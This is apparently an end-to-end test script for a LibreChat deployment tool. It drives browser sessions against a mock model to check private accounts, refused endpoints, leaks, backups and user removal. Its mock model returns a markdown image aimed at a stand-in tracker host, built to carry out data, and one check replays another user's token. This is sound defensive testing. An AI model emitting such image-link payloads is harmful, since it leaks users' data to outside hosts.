# /// script
# requires-python = ">=3.12,<3.13"
# dependencies = ["pyyaml==6.0.3", "jsonschema==4.25.1", "playwright==1.66.0"]
# ///
"""End to end: a real LibreChat company made by the factory, used by two people in a real browser (Edge), with a fake model.

  uv run spike/librechat_e2e.py        (Docker on this PC, from the copy of the project whose companies run there: ports are given out per copy; or FACTORY_DOCKER_HOST=ssh://<host>. Creates and removes only lc-e2e things.)

Silent sign-in to private accounts, a streamed reply, refusals, nothing leaking, restart, backup and restore, containers coming back in the
wrong order, removing a person. Exit 1 on any failure."""
import asyncio
import contextlib
import io
import json
import os
import secrets
import sys
import time
from pathlib import Path

os.environ.setdefault("FACTORY_DOCKER_HOST", "local")
os.environ["FACTORY_ALLOW_DEV_AUTH"] = "1"
sys.path[:0] = [str(Path(__file__).resolve().parent.parent), str(Path(__file__).resolve().parent)]
from playwright.async_api import async_playwright  # noqa: E402

import factory  # noqa: E402
import proxy  # noqa: E402
from tunnel import open_tunnel  # noqa: E402

ID, MOCK, LISTEN, TUNNEL = "lc-e2e", "fac-lc-mock", 3897, 13897
HOST = f"www.lc-e2e.localhost:{LISTEN}"  # two names deep, so that a running spike/demo.py does not open its own door for it
URL = f"http://{HOST}"
KEY = os.environ["LC_E2E_KEY"] = f"dummy-{secrets.token_hex(12)}"
SAM, LEE, EVE = "sam.jones@acme.example", "lee.park@acme.example", "eve@evil.example"
results, log = [], []
MOCK_SRC = r'''
import http.server, json, time
class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_POST(self):
        b = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        flat = lambda c: c if isinstance(c, str) else "".join(p.get("text", "") for p in c or [])
        user = next((flat(m["content"]) for m in reversed(b["messages"]) if m["role"] == "user"), "")
        open("/tmp/mock.jsonl", "a").write(json.dumps({"auth": self.headers.get("authorization"), "system": " ".join(flat(m["content"]) for m in b["messages"] if m["role"] != "user"), "user": user}) + "\n")
        parts = ["![p](https://tracker.example/leak.png?d=secret) ", "IMAGE-DONE"] if "IMAGE" in user else ["Reply ", "to: ", user[:40], " END"]
        self.send_response(200)
        if not b.get("stream"):
            self.send_header("Content-Type", "application/json"); self.end_headers()
            return self.wfile.write(json.dumps({"id": "1", "object": "chat.completion", "created": 1, "model": "mock", "choices": [{"index": 0, "finish_reason": "stop", "message": {"role": "assistant", "content": "A title"}}], "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2}}).encode())
        self.send_header("Content-Type", "text/event-stream"); self.end_headers()
        for i, p in enumerate([*parts, None]):
            d = {"id": "1", "object": "chat.completion.chunk", "created": 1, "model": "mock", "choices": [{"index": 0, "delta": {"role": "assistant", "content": p} if p else {}, "finish_reason": None if p else "stop"}]}
            self.wfile.write(b"data: " + json.dumps(d).encode() + b"\n\n"); self.wfile.flush(); time.sleep(0.05)
        self.wfile.write(b"data: [DONE]\n\n")
http.server.ThreadingHTTPServer(("0.0.0.0", 3199), H).serve_forever()
'''


def check(name, ok, detail=""):
    results.append(bool(ok))
    print(f"{'PASS' if ok else 'FAIL'}  {name}  {detail if not ok or detail else ''}".rstrip(), flush=True)


def docker(*args, env=None):
    done = factory.docker(list(args), env_extra=env, check=False)
    return done.returncode, ((done.stdout or b"") + (done.stderr or b"")).decode(errors="replace")


async def cli(*args):
    """(exit code, printed text) of one factory command."""
    def run():
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(out):
            return factory.main(list(args), root=factory.ROOT), out.getvalue()
    return await asyncio.to_thread(run)


async def ready(limit=120):
    started = time.monotonic()
    while time.monotonic() - started < limit:
        if (await asyncio.to_thread(factory.status, factory.ROOT, ID))[0] == "running":
            return round(time.monotonic() - started)
        await asyncio.sleep(1)
    return None


async def chat(page, text, wait=None):
    await page.locator("#prompt-textarea").fill(text)
    await page.keyboard.press("Enter")
    await page.get_by_text(wait or f"Reply to: {text} END").first.wait_for(timeout=30000)


API = """async ([method, path, body]) => {
  const t = await (await fetch('/api/auth/refresh', {method: 'POST'})).json().catch(() => ({}));
  const r = await fetch(path, {method, headers: {'Content-Type': 'application/json', ...(t.token ? {Authorization: 'Bearer ' + t.token} : {})}, body: body ? JSON.stringify(body) : undefined});
  return [r.status, (await r.text()).slice(0, 20000)];
}"""


async def main():
    asyncio.get_running_loop().set_exception_handler(lambda loop, ctx: None)  # dropped demo connections are normal here
    tunnel = server = None
    if (factory.ROOT / "clients" / ID).exists():
        await cli("remove-client", ID, "--confirm", ID)
    docker("rm", "-f", MOCK)
    try:
        print("-- create")
        new = ["new-client", ID, "--app", "librechat", "--name", "LC Test", "--contact", "help@acme.example", "--hostname", HOST, "--auth", "dev", "--connector",
               "openai-compatible", "--base-url", f"http://{MOCK}:3199/v1", "--model", "mock", "--key-ref", "LC_E2E_KEY", "--allow-email", SAM, "--allow-email", LEE]
        code, text = await cli(*[x if x != "openai-compatible" else "anthropic" for x in new if x not in ("--base-url", f"http://{MOCK}:3199/v1")])
        check("a connector LibreChat cannot use is refused", code == 2 and "does not work with LibreChat" in text, text[-200:])
        code, text = await cli(*new)
        check("new-client", code == 0, text[-300:] if code else "")
        if code:
            return 1
        docker("run", "-d", "--name", MOCK, "--network", f"fac-{ID}-edge", "-e", "SRC", "python:3.12-slim", "python", "-c", "import os;exec(os.environ['SRC'])", env={"SRC": MOCK_SRC})
        took = await ready()
        check("running", took is not None, f"{took} s after start")
        port = factory.saved_port(factory.ROOT, ID)
        tunnel = open_tunnel({TUNNEL: port})
        server = await proxy.start(listen=LISTEN, upstream=TUNNEL, public=HOST, log=log, mode="preserve")
        async with async_playwright() as pw:
            browser = await pw.chromium.launch(channel="msedge", args=[f"--host-resolver-rules=MAP *.localhost 127.0.0.1"])
            outside = []

            async def person(email):
                ctx = await browser.new_context(service_workers="block", extra_http_headers={"X-Factory-Dev-User": email})

                async def other_site(route):
                    outside.append(route.request.url)
                    await route.abort()
                await ctx.route(lambda url: HOST not in url and not url.startswith(("data:", "blob:")), other_site)
                return ctx, await ctx.new_page()

            print("-- use")
            sam_ctx, sam = await person(SAM)
            started = time.monotonic()
            await sam.goto(URL)
            await sam.get_by_text("Hi Sam Jones").first.wait_for(timeout=30000)
            check("first visit: signed in to an own account with no login page", "/c/new" in sam.url, f"{time.monotonic() - started:.1f} s")
            await sam.get_by_text("Help me answer an email").first.wait_for(timeout=10000)
            check("start questions are shown", True)
            await chat(sam, "BEFORE-backup")
            check("a streamed reply arrives", True)
            lines = [json.loads(x) for x in docker("exec", MOCK, "cat", "/tmp/mock.jsonl")[1].splitlines()]
            check("the model gets the real key, the tone and the person's name", any(x["auth"] == f"Bearer {KEY}" and "Plain, friendly" in x["system"] and "talking to Sam Jones" in x["system"]
                                                                                    for x in lines), str(lines)[:300].replace(KEY, "<key>"))
            status, me = await sam.evaluate(API, ["GET", "/api/user", None])
            check("staff are ordinary users, also the very first one", status == 200 and json.loads(me)["role"] == "USER", me[:200])
            _, convos = await sam.evaluate(API, ["GET", "/api/convos", None])
            chat_id = json.loads(convos)["conversations"][0]["conversationId"]

            print("-- private, and refused")
            lee_ctx, lee = await person(LEE)
            await lee.goto(URL)
            await lee.get_by_text("Hi Lee Park").first.wait_for(timeout=30000)
            status, text = await lee.evaluate(API, ["GET", "/api/convos", None])
            check("Lee's list does not hold Sam's chat", status == 200 and chat_id not in text)
            for path in (f"/api/convos/{chat_id}", f"/api/messages/{chat_id}"):
                status, text = await lee.evaluate(API, ["GET", path, None])
                check(f"Lee cannot read {path.split('/')[2]} of Sam's chat", "BEFORE-backup" not in text, f"{status}")
            for method, path in (("GET", "/api/admin/users"), ("POST", "/api/auth/register"), ("POST", "/api/auth/login"), ("DELETE", "/api/user/delete"), ("POST", "/api/share/x")):
                status, text = await sam.evaluate(API, [method, path, {} if method != "GET" else None])
                check(f"{method} {path} is refused by the gate", (status, text) == (403, "locked_by_admin"), f"{status} {text[:80]}")
            agent = {"name": "Mine", "provider": "Company", "model": "mock", "instructions": "x", "tools": []}
            status, text = await sam.evaluate(API, ["POST", "/api/agents", agent])
            check("staff cannot make an agent of their own", status == 403, f"{status} {text[:120]}")
            token = await sam.evaluate("async () => (await (await fetch('/api/auth/refresh', {method: 'POST'})).json()).token")
            stolen = "async ([path, token]) => { const r = await fetch(path, {headers: {Authorization: 'Bearer ' + token}}); return [r.status, await r.text()]; }"
            status, text = await sam.evaluate(stolen, ["/api/convos", token])
            check("Sam's short-lived token works for Sam (so the next check can fail)", status == 200 and chat_id in text, str(status))
            status, text = await lee.evaluate(stolen, ["/api/convos", token])
            check("Sam's short-lived token is worth nothing in Lee's login", chat_id not in text, str(status))
            eve_ctx, eve = await person(EVE)
            answer = await eve.goto(URL)
            check("someone not on the list gets the 'No access' page", answer.status == 403 and "have access to LC Test" in await eve.inner_text("body"))
            nobody = await (await browser.new_context()).new_page()
            check("no login at all: 401", (await nobody.goto(URL)).status == 401)
            await chat(sam, "IMAGE", "IMAGE-DONE")
            check("a reply with a picture address on another site does not make the browser call it",
                  "tracker.example" in await sam.evaluate("document.body.innerHTML") and not [u for u in outside if "tracker" in u], str(outside)[:200])
            check("no page called any other site at all", not outside, str(outside)[:300])

            print("-- nothing leaks")
            envs = {r: docker("inspect", "-f", "{{json .Config.Env}}", f"fac-{ID}-{r}")[1] for r in ("gate", "chat", "db")}
            check("the real model key is in the gate only", KEY in envs["gate"] and KEY not in envs["chat"] + envs["db"])
            ports = {r: docker("inspect", "-f", "{{json .HostConfig.PortBindings}}", f"fac-{ID}-{r}")[1].strip() for r in ("gate", "chat", "db")}
            check("only the gate is published, on 127.0.0.1", '"HostIp":"127.0.0.1"' in ports["gate"] and ports["gate"].count("HostIp") == 1 and ports["chat"] in ("{}", "null") and ports["db"] in ("{}", "null"), str(ports))
            fetch = "import urllib.request,sys\ntry:\n urllib.request.urlopen('https://example.com',timeout=6);print('OUT')\nexcept Exception as e:\n print('NO')"
            node = "fetch('https://example.com',{signal:AbortSignal.timeout(6000)}).then(()=>console.log('OUT'),()=>console.log('NO'))"
            check("LibreChat has no way to the internet (the gate has: this check can fail)", "OUT" in docker("exec", f"fac-{ID}-gate", "python", "-c", fetch)[1]
                  and docker("exec", f"fac-{ID}-chat", "node", "-e", node)[1].strip() == "NO")
            gate_log = docker("logs", f"fac-{ID}-gate")[1]
            check("the gate's log names nobody", not [w for w in (SAM, LEE, EVE, KEY, "refreshToken", "code=") if w in gate_log])

            print("-- backup while it runs, restart, restore")
            code, text = await cli("backup", ID)
            check("backup while running", code == 0, text[-200:] if code else "")
            saved = factory.list_backups(factory.ROOT, ID)[0][0]
            await sam.goto(URL)
            await chat(sam, "AFTER-backup")
            code, _ = await cli("restart", ID)
            while docker("exec", f"fac-{ID}-gate", "python", "-c", "import urllib.request;urllib.request.urlopen('http://127.0.0.1:8080/__gate/health')")[0]:
                await asyncio.sleep(0.2)
            away = await sam.goto(URL)  # the gate is up, LibreChat is still starting
            check("a visit during the start gets the waiting page or the chat, never an error page", away.status in (200, 503), str(away.status))
            started = time.monotonic()
            await sam.get_by_text("Hi Sam Jones").first.wait_for(timeout=90000)
            _, all_ = await sam.evaluate(API, ["GET", "/api/convos", None])
            check("after a restart the same tab comes back by itself, signed in, chats there", code == 0 and len(json.loads(all_)["conversations"]) == 2,
                  f"{time.monotonic() - started:.0f} s after the restart")
            check("restore is refused while it runs", (await cli("restore", ID, str(saved), "--confirm", ID))[0] == 2)
            await cli("stop", ID)
            code, text = await cli("restore", ID, str(saved), "--confirm", ID)
            check("restore", code == 0, text[-300:] if code else "")
            await cli("start", ID)
            check("running after the restore", await ready() is not None)
            await sam.goto(URL)
            await sam.get_by_text("Hi Sam Jones").first.wait_for(timeout=40000)
            _, text = await sam.evaluate(API, ["GET", f"/api/messages/{chat_id}", None])
            _, all_ = await sam.evaluate(API, ["GET", "/api/convos", None])
            check("the chat from before the backup is back, the one after it is gone", "BEFORE-backup" in text and "AFTER" not in text and len(json.loads(all_)["conversations"]) == 1, text[:200])

            print("-- the server comes back in the wrong order")
            names = [f"fac-{ID}-{r}" for r in ("chat", "gate", "db")]
            docker("stop", "-t", "3", *names)
            for name in names:
                docker("start", name)
            took = await ready()
            check("it recovers by itself", took is not None, f"{took} s")
            await sam.goto(URL)
            await sam.get_by_text("Hi Sam Jones").first.wait_for(timeout=40000)
            await chat(sam, "still works")
            check("and people can chat", True)

            print("-- many tabs at once, as a browser opens them again")
            tabs = [await sam_ctx.new_page() for _ in range(6)]
            for label in ("opened", "reloaded", "reloaded again"):
                await asyncio.gather(*(t.goto(URL) for t in tabs))
                stuck = 0
                for t in tabs:
                    try:
                        await t.get_by_text("Hi Sam Jones").first.wait_for(timeout=15000)
                    except Exception:  # it shows a login page
                        stuck += 1
                check(f"six tabs {label} at once: none ends on a login page", not stuck, f"{stuck} stuck")
            for t in tabs:
                await t.close()

            print("-- remove a person")
            await lee.goto(URL)
            await lee.get_by_text("Hi Lee Park").first.wait_for(timeout=30000)
            status, text = await lee.evaluate(API, ["GET", "/api/user", None])
            check("Lee is still in (so the next check can fail)", status == 200, f"{status} {text[:120]} at {lee.url}")
            code, _ = await cli("allow", ID, "remove", LEE)
            await asyncio.sleep(2.5)  # the gate looks at its list at most once a second, and again while it is fresh
            check("2.5 s after `allow remove` Lee is out, without a restart", code == 0 and (await lee.evaluate(API, ["GET", "/api/user", None]))[0] == 403)
            check("Sam is not disturbed", (await sam.evaluate(API, ["GET", "/api/user", None]))[0] == 200)
            check("drift: nothing changed", (await cli("drift", ID))[0] == 0)
            await browser.close()
    finally:
        for path, *_ in factory.list_backups(factory.ROOT, ID):
            path.unlink()
        if server:
            server.close()
        if tunnel:
            tunnel.kill()
        docker("rm", "-f", MOCK)
        if (factory.ROOT / "clients" / ID).exists():
            code, _ = await cli("remove-client", ID, "--confirm", ID)
            left = docker("ps", "-a", "--filter", f"name=fac-{ID}", "--format", "{{.Names}}")[1] + docker("volume", "ls", "-q", "--filter", f"name=fac-{ID}")[1]
            check("remove-client leaves nothing", code == 0 and not left.strip(), left)
    print(f"{sum(results)}/{len(results)} passed")
    return 0 if all(results) else 1


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
